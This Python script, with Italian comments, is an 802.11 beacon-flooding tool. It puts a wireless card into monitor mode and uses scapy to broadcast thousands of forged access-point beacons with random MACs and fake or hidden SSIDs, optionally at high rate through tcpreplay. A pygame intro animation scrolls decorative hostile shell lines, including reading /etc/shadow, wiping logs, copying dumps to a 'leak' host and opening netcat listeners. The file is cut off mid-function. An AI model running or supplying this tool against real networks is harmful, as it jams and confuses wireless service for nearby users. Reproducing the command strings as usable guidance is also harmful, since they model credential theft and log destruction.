#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
beacon_flooder.py — beacon spammer 802.11 con front-end pygame.

Uso:
  sudo ./beacon_flooder.py
  sudo ./beacon_flooder.py -p "TIM-" -n 5000 -c 1,6,11 --fast
  sudo ./beacon_flooder.py -p "Casa" -n 800 --suffix-len 1
  sudo ./beacon_flooder.py --file ssid.txt -n 3000 --hidden
  sudo ./beacon_flooder.py -p test -n 20 --dry-run

DISCLAIMER! use it only for authorized testing.
"""

import argparse
import math
import os
import random
import shutil
import signal
import string
import subprocess
import sys
import threading
import time

import pygame

try:
    from scapy.all import (
        Dot11, Dot11Beacon, Dot11Elt, RadioTap, conf, sendp, sendpfast,
    )
except ImportError:
    sys.exit("scapy mancante:  pip install --break-system-packages scapy")

# ----------------------------------------------------------------------------
# COSTANTI CLI (invariate)
# ----------------------------------------------------------------------------
SSID_MAX = 32
MAX_COUNT = 20000
MAX_SUFFIX = 8
DEFAULT_COUNT = 1000
DEFAULT_SUFFIX_LEN = 2
DEFAULT_ALPHABET = string.ascii_uppercase + string.digits

RATES = b"\x82\x84\x8b\x96\x0c\x12\x18\x24"

RSN_BODY = (
    b"\x01\x00"
    b"\x00\x0f\xac\x04"
    b"\x01\x00\x00\x0f\xac\x04"
    b"\x01\x00\x00\x0f\xac\x02"
    b"\x00\x00"
)

VENDOR_OUI = b"\x00\x50\xf2\x99"


# ----------------------------------------------------------------------------
# FUNZIONI CLI (INVARIATE)
# ----------------------------------------------------------------------------
def run(cmd):
    return subprocess.run(cmd, capture_output=True, text=True)


def need(tool):
    if shutil.which(tool) is None:
        sys.exit(f"tool richiesto non trovato: {tool}")


def phy_of(iface):
    try:
        return os.path.basename(os.readlink(f"/sys/class/net/{iface}/phy80211"))
    except OSError:
        return None


def list_interfaces():
    found = []
    try:
        res = run(["iw", "dev"])
        if res.returncode == 0:
            cur = None
            for line in res.stdout.splitlines():
                s = line.strip()
                if s.startswith("Interface "):
                    cur = s.split(None, 1)[1]
                    found.append([cur, "managed"])
                elif s.startswith("type ") and cur:
                    found[-1][1] = s.split(None, 1)[1]
    except FileNotFoundError:
        pass
    if not found:
        try:
            for name in os.listdir("/sys/class/net"):
                if os.path.isdir(f"/sys/class/net/{name}/wireless"):
                    found.append([name, "unknown"])
        except OSError:
            pass
    return [(n, t) for n, t in found]


def set_link(iface, state):
    run(["ip", "link", "set", "dev", iface, state])


def set_channel(iface, ch):
    r = run(["iw", "dev", iface, "set", "channel", str(ch)])
    if r.returncode != 0:
        print(f"\n[!] canale {ch} non impostabile: "
              f"{(r.stderr or r.stdout).strip()}")


class IfaceState:
    def __init__(self):
        self.name = None
        self.created = False
        self.orig_type = None
        self.done = False

    def restore(self):
        if self.done or not self.name:
            return
        self.done = True
        set_link(self.name, "down")
        if self.created:
            run(["iw", "dev", self.name, "del"])
        else:
            run(["iw", "dev", self.name, "set", "type", self.orig_type or "managed"])
            set_link(self.name, "up")


def prepare_monitor(explicit):
    st = IfaceState()

    if explicit:
        st.name = explicit
        st.orig_type = dict(list_interfaces()).get(explicit, "managed")
        if st.orig_type != "monitor":
            set_link(explicit, "down")
            r = run(["iw", "dev", explicit, "set", "type", "monitor"])
            if r.returncode != 0:
                raise SystemExit(f"impossibile mettere {explicit} in monitor: "
                                 f"{(r.stderr or r.stdout).strip()}")
    else:
        existing = [n for n, t in list_interfaces() if t == "monitor"]
        if existing:
            st.name = existing[0]
            st.orig_type = "monitor"
        else:
            target = next(((n, t) for n, t in list_interfaces() if phy_of(n)), None)
            if not target:
                raise SystemExit("nessuna interfaccia wireless trovata")
            name, _ = target
            phy = phy_of(name)
            set_link(name, "down")
            r = run(["iw", "phy", phy, "interface", "add", "bfmon0",
                     "type", "monitor"])
            if r.returncode == 0:
                st.name, st.created = "bfmon0", True
            else:
                r = run(["iw", "dev", name, "set", "type", "monitor"])
                if r.returncode != 0:
                    raise SystemExit("attivazione monitor fallita: "
                                     f"{(r.stderr or r.stdout).strip()}")
                st.name, st.orig_type = name, "managed"

    set_link(st.name, "up")
    run(["ip", "link", "set", "dev", st.name, "txqueuelen", "1000"])

    info = run(["iw", "dev", st.name, "info"]).stdout
    if "type monitor" not in info:
        st.restore()
        raise SystemExit(f"{st.name} non è in monitor mode")
    return st


def random_mac():
    b = [random.getrandbits(8) for _ in range(6)]
    b[0] = (b[0] & 0xFC) | 0x02
    return ":".join(f"{x:02x}" for x in b)


def build_beacon(ssid, bssid, privacy, note):
    """Restituisce (frame_con_canale_a_0, offset_del_byte_canale)."""
    cap = 0x0001 | 0x0020 | 0x0400
    if privacy:
        cap |= 0x0010

    head = bytes(
        RadioTap()
        / Dot11(type=0, subtype=8,
                addr1="ff:ff:ff:ff:ff:ff", addr2=bssid, addr3=bssid)
        / Dot11Beacon(timestamp=int(time.time() * 1_000_000) & 0xFFFFFFFFFFFFFFFF,
                      beacon_interval=100, cap=cap)
        / Dot11Elt(ID=0, info=ssid)
        / Dot11Elt(ID=1, info=RATES)
    )

    tail = b"\x2a\x01\x00"                       # ERP
    if privacy:
        tail += bytes([48, len(RSN_BODY)]) + RSN_BODY
    if note:
        nb = note.encode()[:64]
        tail += bytes([221, len(VENDOR_OUI) + len(nb)]) + VENDOR_OUI + nb

    ds_off = len(head) + 2
    return head + b"\x03\x01\x00" + tail, ds_off


def encode_base(num, alphabet, width):
    base = len(alphabet)
    out = []
    for _ in range(width):
        out.append(alphabet[num % base])
        num //= base
    return "".join(reversed(out))


def unique_suffixes(n, length, alphabet, extra=0):
    """n suffissi distinti, più una scorta limitata allo spazio residuo."""
    if len(alphabet) < 2:
        return [alphabet * length] * n
    space = len(alphabet) ** length
    while space < n:
        length += 1
        if length > MAX_SUFFIX:
            sys.exit(f"troppi SSID per un suffisso da {MAX_SUFFIX} caratteri")
        space = len(alphabet) ** length
    take = min(n + extra, space)
    return [encode_base(i, alphabet, length)
            for i in random.sample(range(space), take)]


def sanitize(text):
    return text.encode("utf-8", "replace")[:SSID_MAX]


def build_ssids(args):
    if args.hidden:
        return [b""] * args.count

    lines = None
    if args.mode == "file":
        with open(args.file, encoding="utf-8", errors="replace") as fh:
            lines = [ln.strip() for ln in fh if ln.strip()]
        if not lines:
            sys.exit(f"file vuoto: {args.file}")

    suffixes = unique_suffixes(args.count, args.suffix_len,
                               args.alphabet or DEFAULT_ALPHABET,
                               extra=args.count // 4 + 32)

    out, seen, i = [], set(), 0
    while len(out) < args.count and i < len(suffixes):
        suf = suffixes[i]
        i += 1

        if args.mode == "file":
            body = lines[len(out) % len(lines)]
            body = f"{body}-{suf}"
            if args.prefix:
                body = f"{args.prefix}-{body}"
        elif args.mode == "seq":
            body = f"{args.prefix}-{suf}" if args.prefix else suf
        else:
            body = f"{args.prefix}-{suf}" if args.prefix else suf

        if args.ssid_pass and args.password:
            body = f"{body}-{args.password}"

        key = sanitize(body)
        if not key or key in seen:
            continue
        seen.add(key)
        out.append(key)

    if len(out) < args.count:
        print(f"[!] generati {len(out)} SSID invece di {args.count} "
              f"(prefisso troppo lungo o spazio esaurito)")
    return out


def emit(frames, iface, rate, fast):
    if fast:
        kw = {"iface": iface, "file_cache": True}
        if rate:
            kw["pps"] = rate
        sendpfast(frames, **kw)
    else:
        sendp(frames, iface=iface, inter=(1.0 / rate if rate else 0), verbose=False)


def parse_args(argv=None):
    p = argparse.ArgumentParser(
        description="Beacon spammer 802.11 (dimostrativo).",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__.split("Uso:")[1] if "Uso:" in __doc__ else None)

    p.add_argument("-i", "--interface", help="interfaccia wireless (default: auto)")
    p.add_argument("-p", "--prefix", help="prefisso SSID")
    p.add_argument("-n", "--count", type=int, default=DEFAULT_COUNT,
                   help=f"numero di SSID finti (default {DEFAULT_COUNT}, "
                        f"max {MAX_COUNT})")
    p.add_argument("-c", "--channels", default=None,
                   help="canali separati da virgola (default: canale 6)")
    p.add_argument("-R", "--rate", type=int, default=0,
                   help="packet/s (0 = massima velocità)")
    p.add_argument("-r", "--repeat", type=int, default=0,
                   help="giri completi prima di fermarsi (0 = infinito)")
    p.add_argument("-d", "--duration", type=float, default=0,
                   help="durata in secondi (0 = infinito)")
    p.add_argument("-P", "--password", default=None,
                   help="password veicolata nel vendor IE")
    p.add_argument("--ssid-pass", action="store_true",
                   help="aggiunge la password anche in coda all'SSID")
    p.add_argument("-s", "--suffix-len", type=int, default=DEFAULT_SUFFIX_LEN,
                   help=f"caratteri casuali dopo il '-' "
                        f"(default {DEFAULT_SUFFIX_LEN})")
    p.add_argument("-A", "--alphabet", default=DEFAULT_ALPHABET,
                   help="alfabeto del suffisso (default A-Z0-9)")
    p.add_argument("--mode", choices=("random", "seq", "file"), default="random")
    p.add_argument("--file", help="file di SSID (una per riga)")
    p.add_argument("--hidden", action="store_true",
                   help="flood di SSID nascosti (lunghezza 0)")
    p.add_argument("--no-wpa", action="store_true", help="beacon aperti, senza RSN")
    p.add_argument("--fast", action="store_true",
                   help="usa tcpreplay (molto più veloce)")
    p.add_argument("--kill", action="store_true",
                   help="airmon-ng check kill prima di partire")
    p.add_argument("--no-restore", action="store_true",
                   help="non ripristinare l'interfaccia all'uscita")
    p.add_argument("--dry-run", action="store_true", help="solo stampa gli SSID")
    args = p.parse_args(argv)

    if not 1 <= args.count <= MAX_COUNT:
        p.error(f"--count deve essere tra 1 e {MAX_COUNT}")
    if not 0 <= args.suffix_len <= MAX_SUFFIX:
        p.error(f"--suffix-len deve essere tra 0 e {MAX_SUFFIX}")
    if args.file and args.mode != "file":
        args.mode = "file"
    if args.mode == "file" and not args.file:
        p.error("--mode file richiede --file")
    if args.channels:
        try:
            args.channel_list = [int(c) for c in args.channels.split(",") if c]
        except ValueError:
            p.error("--channels non valido")
        if not args.channel_list:
            p.error("--channels vuoto")
    else:
        args.channel_list = [6]
    if args.fast and shutil.which("tcpreplay") is None:
        p.error("--fast richiede tcpreplay (apt install tcpreplay)")
    return args


# ----------------------------------------------------------------------------
# ANIMAZIONE (INVARIATA, tranne il testo "DATA BREACH EXPOSER" → "BEACON FLOODER")
# ----------------------------------------------------------------------------
W, H = 1280, 720
FPS = 60
WHITE = (255, 255, 255)
BLACK = (0, 0, 0)
GREY = (150, 150, 150)
CLEAR = (0, 0, 0, 0)

FLOOR_Y = H - 60
WALL_L, WALL_R = 30, W - 30
GRAVITY = 1900.0

BOOT_T = 4.5
BASE_CY = H // 2 - 40
SHOVE = 85.0

HEX = "0123456789abcdef"

CMDS = [
    "nmap -sS -p- {ip}", "ssh -i id_rsa admin@{ip}", "cat /etc/shadow | head -n 20",
    "./exploit --target {ip} --port {port}", "hydra -l root -P rockyou.txt {ip} ssh",
    "sqlmap -u http://{ip}/login.php --dump --batch", "john --wordlist=pw.lst hashes.txt",
    "curl -s http://{ip}/api/v1/users | jq .", "chmod +x payload.bin && ./payload.bin",
    "dd if=/dev/sda of=/mnt/dump.img bs=4M", "tcpdump -i eth0 -w cap_{n}.pcap",
    "msfconsole -q -x 'use exploit/multi/handler'", "scp dump_{n}.tar.gz leak@{ip}:/srv/",
    "iptables -F && iptables -X", "rm -rf /var/log/*", "nc -lvnp {port}",
]
SERVICES = ["Started Network Manager", "Mounted /boot/efi", "Reached target Multi-User System",
            "Started OpenSSH Daemon", "Loaded Kernel Modules", "Started Crypto Services",
            "Mounted /dev/hugepages", "Started Dump Collector", "Started Tor Relay"]
KMSG = ["acpi: bus type PCI registered", "ata1: SATA link up 6.0 Gbps", "usb 1-1: new high-speed device",
        "random: crng init done", "EXT4-fs (sda2): mounted filesystem", "NET: Registered protocol family 17",
        "tcp: Hash tables configured", "Freeing unused kernel memory: 2048K", "audit: initializing netlink"]
MISC = ["Injecting payload ...", "Bypassing firewall ...", "Decrypting vault ...", "Escalating privileges ...",
        "Dumping credentials ...", "Spawning shell ...", "Exfiltrating data ...", "Cracking hash ..."]


def mono(size, bold=False):
    return pygame.font.SysFont("consolas,couriernew,dejavusansmono,menlo,monospace", size, bold=bold)


def hx(n):
    return "".join(random.choice(HEX) for _ in range(n))


def rip():
    return ".".join(str(random.randint(1, 254)) for _ in range(4))


def random_line():
    r = random.random()
    if r < 0.30:
        cmd = random.choice(CMDS).format(ip=rip(), port=random.randint(20, 65535), n=random.randint(1, 99))
        return "root@vexth:~# " + cmd
    if r < 0.45:
        return "[  OK  ] " + random.choice(SERVICES)
    if r < 0.70:
        data = " ".join(hx(2) for _ in range(16))
        return f"0x{hx(8)}: {data}  {''.join(random.choice('.:;abcxyz#%&') for _ in range(16))}"
    if r < 0.88:
        return f"[{random.uniform(0, 9999):10.6f}] " + random.choice(KMSG)
    return f"[{random.randint(0, 100):3d}%] " + random.choice(MISC) + f" {hx(6)}"


class Boot:
    CPS = 4200

    def __init__(self):
        self.font = mono(11)
        self.lh = 12
        self.max_lines = H // self.lh + 2
        self.lines = []
        self.cur = ""
        self.target = random_line()
        self.budget = 0.0

    def update(self, dt):
        self.budget += self.CPS * dt
        n = int(self.budget)
        self.budget -= n
        while n > 0:
            k = min(n, len(self.target) - len(self.cur))
            self.cur += self.target[len(self.cur):len(self.cur) + k]
            n -= k
            if len(self.cur) == len(self.target):
                col = WHITE if random.random() < 0.15 else GREY
                self.lines.append(self.font.render(self.cur, False, col))
                if len(self.lines) > self.max_lines:
                    self.lines.pop(0)
                self.cur = ""
                self.target = random_line()

    def draw(self, c):
        total = len(self.lines) + 1
        y = 0 if total * self.lh <= H else H - total * self.lh
        for s in self.lines:
            c.blit(s, (6, y))
            y += self.lh
        if self.cur:
            c.blit(self.font.render(self.cur + "_", False, WHITE), (6, y))


def make_skull():
    s = pygame.Surface((340, 380), pygame.SRCALPHA)
    pygame.draw.ellipse(s, WHITE, (20, 10, 300, 260))
    pygame.draw.polygon(s, WHITE, [(55, 200), (95, 262), (245, 262), (285, 200)])
    pygame.draw.rect(s, WHITE, (88, 240, 164, 110), border_radius=18)
    pygame.draw.polygon(s, CLEAR, [(62, 135), (150, 150), (152, 205), (105, 214), (68, 185)])
    pygame.draw.polygon(s, CLEAR, [(278, 135), (190, 150), (188, 205), (235, 214), (272, 185)])
    pygame.draw.polygon(s, CLEAR, [(170, 208), (150, 252), (190, 252)])
    pygame.draw.line(s, CLEAR, (96, 292), (244, 292), 4)
    for x in range(114, 244, 22):
        pygame.draw.line(s, CLEAR, (x, 292), (x, 346), 4)
    return s


def make_hammer():
    s = pygame.Surface((170, 540), pygame.SRCALPHA)
    pygame.draw.rect(s, WHITE, (73, 0, 24, 450), border_radius=6)
    for y in range(30, 320, 18):
        pygame.draw.line(s, CLEAR, (73, y), (96, y + 10), 3)
    pygame.draw.rect(s, WHITE, (58, 415, 54, 40))
    pygame.draw.rect(s, WHITE, (0, 440, 170, 100), border_radius=10)
    pygame.draw.line(s, CLEAR, (28, 446), (28, 534), 4)
    pygame.draw.line(s, CLEAR, (142, 446), (142, 534), 4)
    return s


def clip(poly, a, b):
    """Taglia il poligono tenendo la parte piu' vicina al seme a."""
    mx, my = (a[0] + b[0]) / 2, (a[1] + b[1]) / 2
    dx, dy = b[0] - a[0], b[1] - a[1]
    out = []
    n = len(poly)
    for i in range(n):
        p, q = poly[i], poly[(i + 1) % n]
        fp = (p[0] - mx) * dx + (p[1] - my) * dy
        fq = (q[0] - mx) * dx + (q[1] - my) * dy
        if fp <= 0:
            out.append(p)
        if (fp < 0 < fq) or (fq < 0 < fp):
            t = fp / (fp - fq)
            out.append((p[0] + (q[0] - p[0]) * t, p[1] + (q[1] - p[1]) * t))
    return out


class Shard:
    MU = 0.55
    REST = 0.35

    def __init__(self, img, pts, mask, cx, cy, area, com0):
        self.img, self.pts, self.mask = img, pts, mask
        self.cx, self.cy, self.area, self.com0 = cx, cy, area, com0
        self.I = max(50.0, sum(x * x + y * y for x, y in pts) / len(pts) * 0.6)
        self.pos = pygame.Vector2()
        self.vel = pygame.Vector2()
        self.ang = 0.0
        self.w = 0.0
        self.sleep = False
        self.sleep_t = 0.0
        self.alpha = 255.0
        self.fading = False

    def world_pts(self):
        c, s = math.cos(self.ang), math.sin(self.ang)
        px, py = self.pos.x, self.pos.y
        return [(px + x * c - y * s, py + x * s + y * c) for x, y in self.pts]

    @staticmethod
    def _pen(n, p):
        if n[1] < 0:
            return p[1] - FLOOR_Y
        if n[0] > 0:
            return WALL_L - p[0]
        return p[0] - WALL_R

    def collide(self):
        touching = False
        for n in ((0, -1), (1, 0), (-1, 0)):
            deepest = 0.0
            for p in self.world_pts():
                d = self._pen(n, p)
                if d <= 0:
                    continue
                deepest = max(deepest, d)
                rx, ry = p[0] - self.pos.x, p[1] - self.pos.y
                vpx = self.vel.x - self.w * ry
                vpy = self.vel.y + self.w * rx
                vn = vpx * n[0] + vpy * n[1]
                if vn >= 0:
                    continue
                e = 0.0 if vn > -70 else self.REST
                rn = rx * n[1] - ry * n[0]
                J = -(1 + e) * vn / (1 + rn * rn / self.I)
                self.vel.x += n[0] * J
                self.vel.y += n[1] * J
                self.w += rn * J / self.I
                tx, ty = -n[1], n[0]
                vpx = self.vel.x - self.w * ry
                vpy = self.vel.y + self.w * rx
                vt = vpx * tx + vpy * ty
                rt = rx * ty - ry * tx
                Jt = -vt / (1 + rt * rt / self.I)
                Jt = max(-self.MU * J, min(self.MU * J, Jt))
                self.vel.x += tx * Jt
                self.vel.y += ty * Jt
                self.w += rt * Jt / self.I
            if deepest > 0:
                self.pos.x += n[0] * deepest
                self.pos.y += n[1] * deepest
                if n[1] < 0:
                    touching = True
        return touching

    def step(self, dt):
        if self.sleep:
            return
        self.vel.y += GRAVITY * dt
        self.pos += self.vel * dt
        self.ang += self.w * dt
        self.w *= max(0.0, 1 - 0.2 * dt)
        touching = False
        for _ in range(3):
            touching = self.collide() or touching
        if touching and self.vel.length_squared() < 30 * 30 and abs(self.w) < 0.6:
            self.sleep_t += dt
            if self.sleep_t > 0.35:
                self.sleep = True
                self.vel.update(0, 0)
                self.w = 0.0
        else:
            self.sleep_t = 0.0

    def draw(self, c):
        rot = pygame.transform.rotate(self.img, -math.degrees(self.ang))
        if self.alpha < 255:
            rot.set_alpha(max(0, int(self.alpha)))
        c.blit(rot, rot.get_rect(center=(self.pos.x, self.pos.y)))


def make_shards(skull, impact):
    sw, sh = skull.get_size()
    seeds = []
    for _ in range(34):
        a = random.uniform(0, math.tau)
        r = (random.random() ** 1.7) * 190
        x = min(max(impact[0] + math.cos(a) * r * 1.15, 0), sw)
        y = min(max(impact[1] + math.sin(a) * r * 0.9, 0), sh)
        seeds.append((x, y))
    for _ in range(10):
        seeds.append((random.uniform(0, sw), random.uniform(sh * 0.4, sh)))

    shards = []
    for i, s in enumerate(seeds):
        poly = [(0, 0), (sw, 0), (sw, sh), (0, sh)]
        for j, o in enumerate(seeds):
            if i != j:
                poly = clip(poly, s, o)
                if len(poly) < 3:
                    break
        if len(poly) < 3:
            continue
        xs = [p[0] for p in poly]
        ys = [p[1] for p in poly]
        x0, y0 = max(0, int(math.floor(min(xs)))), max(0, int(math.floor(min(ys))))
        x1, y1 = min(sw, int(math.ceil(max(xs)))), min(sh, int(math.ceil(max(ys))))
        w, h = x1 - x0, y1 - y0
        if w < 2 or h < 2:
            continue
        img = pygame.Surface((w, h), pygame.SRCALPHA)
        img.blit(skull, (0, 0), pygame.Rect(x0, y0, w, h))
        m = pygame.Surface((w, h), pygame.SRCALPHA)
        pygame.draw.polygon(m, WHITE, [(px - x0, py - y0) for px, py in poly])
        img.blit(m, (0, 0), special_flags=pygame.BLEND_RGBA_MULT)
        mask = pygame.mask.from_surface(img, 40)
        area = mask.count()
        if area < 60:
            continue
        cx, cy = mask.centroid()
        outline = mask.outline(1)
        if len(outline) < 3:
            outline = [(0, 0), (w, 0), (w, h), (0, h)]
        rel = [(px - cx, py - cy) for px, py in outline[::4]] or [(0, 0)]
        R = max(math.hypot(x, y) for x, y in rel)
        size = int(2 * R) + 14
        padded = pygame.Surface((size, size), pygame.SRCALPHA)
        offx, offy = size // 2 - int(cx), size // 2 - int(cy)
        padded.blit(img, (offx, offy))
        pygame.draw.lines(padded, (90, 90, 90), True,
                          [(px + offx, py + offy) for px, py in outline], 1)
        shards.append(Shard(padded, rel, mask, cx, cy, area, (x0 + cx, y0 + cy)))
    return shards


class Particle:
    __slots__ = ("x", "y", "vx", "vy", "size", "mode", "tx", "ty", "delay", "k")

    def __init__(self, x, y, vx, vy, size):
        self.x, self.y, self.vx, self.vy, self.size = x, y, vx, vy, size
        self.mode = 0
        self.tx = self.ty = 0.0
        self.delay = None
        self.k = 60.0

    def update(self, dt, yoff):
        if self.mode == 0:
            self.vy += GRAVITY * dt
            self.x += self.vx * dt
            self.y += self.vy * dt
            if self.y > FLOOR_Y:
                self.y = FLOOR_Y
                self.vy = -self.vy * 0.35 if self.vy > 80 else 0.0
                self.vx *= max(0.0, 1 - 8 * dt)
            if self.x < WALL_L:
                self.x, self.vx = WALL_L, -self.vx * 0.5
            elif self.x > WALL_R:
                self.x, self.vx = WALL_R, -self.vx * 0.5
            if self.delay is not None:
                self.delay -= dt
                if self.delay <= 0:
                    self.mode = 1
                    self.size = 3
                    self.vy -= random.uniform(80, 320)
                    self.vx += random.uniform(-80, 80)
        elif self.mode == 1:
            gx, gy = self.tx, self.ty + yoff
            c = 2 * math.sqrt(self.k) * 0.9
            self.vx += (self.k * (gx - self.x) - c * self.vx) * dt
            self.vy += (self.k * (gy - self.y) - c * self.vy) * dt
            self.x += self.vx * dt
            self.y += self.vy * dt
            if abs(gx - self.x) < 1 and abs(gy - self.y) < 1 and abs(self.vx) + abs(self.vy) < 30:
                self.mode = 2
        else:
            self.x, self.y = self.tx, self.ty + yoff


class Intro:
    def __init__(self):
        self.boot = Boot()
        self.skull = make_skull()
        self.hammer = make_hammer()
        self.skull_pos = (W // 2 - 170, H // 2 - 200)
        self.hit_y = self.skull_pos[1] + 28
        self.flash_surf = pygame.Surface((W, H))
        self.flash_surf.fill(WHITE)
        self.fade_surf = pygame.Surface((W, H))

        txt = mono(64, True).render("MADE BY VEXTH TECH", True, WHITE)
        tw, th = txt.get_size()
        m = pygame.mask.from_surface(txt, 110)
        ox, oy = W // 2 - tw // 2, BASE_CY - th // 2
        self.targets = [(ox + x + 1, oy + y + 1)
                        for y in range(0, th, 3) for x in range(0, tw, 3)
                        if m.get_at((min(x + 1, tw - 1), min(y + 1, th - 1)))]
        self.b_top0 = min(t[1] for t in self.targets) - 1

        f = mono(52, True)
        t = f.render("BEACON FLOODER", True, WHITE)   # <-- unica modifica richiesta
        self.A = pygame.Surface((t.get_width() + 52, t.get_height() + 28))
        self.A.fill(BLACK)
        self.A.blit(t, (26, 14))
        pygame.draw.rect(self.A, WHITE, self.A.get_rect(), 4)

        self.phase = "boot"
        self.pt = 0.0
        self.done = False
        self.shards = []
        self.particles = []
        self.hy, self.hv = -8.0, 0.0
        self.flash = 0.0
        self.shake = 0.0
        self.yoff, self.vb, self.b_target = 0.0, 0.0, 0.0
        self.ay, self.avy = -200.0, 0.0
        self.hit_b = False
        self.rest_t = 0.0
        self.gl_t, self.gl_on = 1.0, 0.0

    def set_phase(self, p):
        self.phase, self.pt = p, 0.0

    def shatter(self):
        impact = (170, 26)
        iw = pygame.Vector2(self.skull_pos[0] + impact[0], self.skull_pos[1] + impact[1])
        self.shards = make_shards(self.skull, impact)
        for s in self.shards:
            s.pos.update(self.skull_pos[0] + s.com0[0], self.skull_pos[1] + s.com0[1])
            d = s.pos - iw
            dist = max(1.0, d.length())
            u = d / dist
            speed = (520 * math.exp(-dist / 230) + 110) * random.uniform(0.75, 1.2)
            s.vel = u * speed + pygame.Vector2(0, 420 * math.exp(-dist / 140) + random.uniform(0, 120))
            s.vel.y -= random.uniform(150, 380) * math.exp(-dist / 260)
            s.w = random.uniform(-1, 1) * (3 + speed / 90)
        for _ in range(180):
            a = random.uniform(-math.pi, 0)
            sp = random.uniform(200, 900)
            self.particles.append(Particle(iw.x + random.uniform(-70, 70), iw.y + random.uniform(-5, 40),
                                           math.cos(a) * sp, math.sin(a) * sp - 50, random.randint(3, 5)))
        self.hv = -200.0

    def crumble(self):
        N = len(self.targets)
        need = max(0, N - len(self.particles))
        total = sum(s.area for s in self.shards)
        counts = [int(need * s.area / total) for s in self.shards]
        counts[counts.index(max(counts))] += need - sum(counts)
        for s, n in zip(self.shards, counts):
            c, sn = math.cos(s.ang), math.sin(s.ang)
            w, h = s.mask.get_size()
            for _ in range(n):
                x = y = 0
                for _t in range(25):
                    x, y = random.randrange(w), random.randrange(h)
                    if s.mask.get_at((x, y)):
                        break
                rx, ry = x - s.cx, y - s.cy
                self.particles.append(Particle(
                    s.pos.x + rx * c - ry * sn, s.pos.y + rx * sn + ry * c,
                    random.uniform(-60, 60), random.uniform(-160, 0), 3))
            s.fading = True
        ps = sorted(self.particles, key=lambda p: p.x + random.uniform(-250, 250))
        ts = sorted(self.targets)
        for p, t in zip(ps, ts):
            p.tx, p.ty = t
            p.k = random.uniform(45, 100)
            p.delay = random.uniform(0.1, 1.2)

    def update(self, dt):
        self.pt += dt
        ph = self.phase
        self.flash = max(0.0, self.flash - 900 * dt)
        self.shake = max(0.0, self.shake - 70 * dt)

        if ph == "boot":
            self.boot.update(dt)
            if self.pt >= BOOT_T:
                self.set_phase("black")
        elif ph == "black":
            if self.pt >= 1.0:
                self.set_phase("skull_in")
        elif ph == "skull_in":
            if self.pt >= 1.4:
                self.set_phase("hold")
        elif ph == "hold":
            if self.pt >= 1.4:
                self.hy, self.hv = -8.0, 0.0
                self.set_phase("hammer")
        elif ph == "hammer":
            if self.pt > 0.35:
                self.hv += 6500 * dt
                self.hy += self.hv * dt
                if self.hy >= self.hit_y:
                    self.hy = self.hit_y
                    self.flash, self.shake = 255.0, 24.0
                    self.set_phase("hitstop")
        elif ph == "hitstop":
            if self.pt >= 0.08:
                self.shatter()
                self.set_phase("debris")
        elif ph in ("debris", "crumble"):
            self.hv -= 3500 * dt
            self.hy += self.hv * dt
            for s in self.shards:
                for _ in range(2):
                    s.step(dt / 2)
            for s in self.shards:
                if s.fading:
                    s.alpha -= 255 / 0.35 * dt
            self.shards = [s for s in self.shards if s.alpha > 0]
            for p in self.particles:
                p.update(dt, 0.0)
            if ph == "debris":
                if self.pt >= 2.4 and (all(s.sleep for s in self.shards) or self.pt > 3.8):
                    self.crumble()
                    self.set_phase("crumble")
            elif all(p.mode == 2 for p in self.particles) or self.pt > 5.5:
                for p in self.particles:
                    p.mode = 2
                self.ay, self.avy = -self.A.get_height() / 2 - 10, 0.0
                self.set_phase("breach")
        elif ph in ("breach", "final"):
            self.update_breach(dt)
            if ph == "breach" and (self.rest_t > 0.5 or self.pt > 7.0):
                self.set_phase("final")
                self.done = True   # <-- segnala "animazione finita"
            # "final" resta fermo: si esce solo con INVIO

        self.gl_t -= dt
        if self.gl_on > 0:
            self.gl_on -= dt
        if self.gl_t <= 0:
            self.gl_on, self.gl_t = 0.12, random.uniform(0.6, 1.6)

    def update_breach(self, dt):
        k, c = 170.0, 9.0
        self.vb += (k * (self.b_target - self.yoff) - c * self.vb) * dt
        self.yoff += self.vb * dt
        for p in self.particles:
            p.update(dt, self.yoff)

        mA, mB = 1.0, 5.0
        self.avy += 2600 * dt
        self.ay += self.avy * dt
        ha = self.A.get_height()
        top = self.b_top0 + self.yoff - 2
        contact = False
        if self.ay + ha / 2 > top:
            vrel = self.avy - self.vb
            if vrel > 0:
                e = 0.6 if vrel > 180 else 0.0
                j = (1 + e) * vrel / (1 / mA + 1 / mB)
                self.avy -= j / mA
                self.vb += j / mB
                if vrel > 180 and not self.hit_b:
                    self.hit_b = True
                    self.b_target = SHOVE
                    self.shake = 14.0
                    self.flash = 70.0
            self.ay = top - ha / 2
            contact = True
        if (contact and abs(self.avy) < 40 and abs(self.vb) < 30
                and abs(self.yoff - self.b_target) < 6 and self.hit_b):
            self.rest_t += dt
        else:
            self.rest_t = 0.0

    def shake_offset(self):
        if self.shake < 0.5:
            return 0, 0
        m = int(self.shake)
        return random.randint(-m, m), random.randint(-m, m)

    def draw_skull(self, c, jitter=0, alpha=255):
        x = self.skull_pos[0] + (random.randint(-jitter, jitter) if jitter else 0)
        y = self.skull_pos[1] + (random.randint(-jitter, jitter) if jitter else 0)
        if alpha < 255:
            tmp = self.skull.copy()
            tmp.set_alpha(alpha)
            c.blit(tmp, (x, y))
        else:
            c.blit(self.skull, (x, y))

    def draw_A(self, c):
        x, y = W // 2 - self.A.get_width() // 2, int(self.ay - self.A.get_height() / 2)
        if self.gl_on > 0 and self.phase != "breach":
            h = self.A.get_height()
            by = 0
            while by < h:
                bh = random.randint(4, 14)
                dx = random.randint(-18, 18) if random.random() < 0.45 else 0
                c.blit(self.A, (x + dx, y + by), pygame.Rect(0, by, self.A.get_width(), bh))
                by += bh
        else:
            c.blit(self.A, (x, y))

    def draw(self, c):
        c.fill(BLACK)
        ph = self.phase
        if ph == "boot":
            left = BOOT_T - self.pt
            if not (left < 0.45 and random.random() < 0.4):
                self.boot.draw(c)
        elif ph == "skull_in":
            a = min(1.0, self.pt / 1.2)
            if random.random() >= 0.35 * (1 - a):
                self.draw_skull(c, int(8 * (1 - a)), int(255 * a))
        elif ph == "hold":
            jit = int(max(0.0, self.pt - 0.8) / 0.6 * 3)
            self.draw_skull(c, jit)
        elif ph in ("hammer", "hitstop"):
            self.draw_skull(c)
            c.blit(self.hammer, (W // 2 - 85, int(self.hy) - 540))
        else:
            for s in self.shards:
                s.draw(c)
            for p in self.particles:
                c.fill(WHITE, (int(p.x), int(p.y), p.size, p.size))
            if self.hy > 0 and ph == "debris":
                c.blit(self.hammer, (W // 2 - 85, int(self.hy) - 540))
            if ph in ("breach", "final"):
                self.draw_A(c)
        if self.flash > 0:
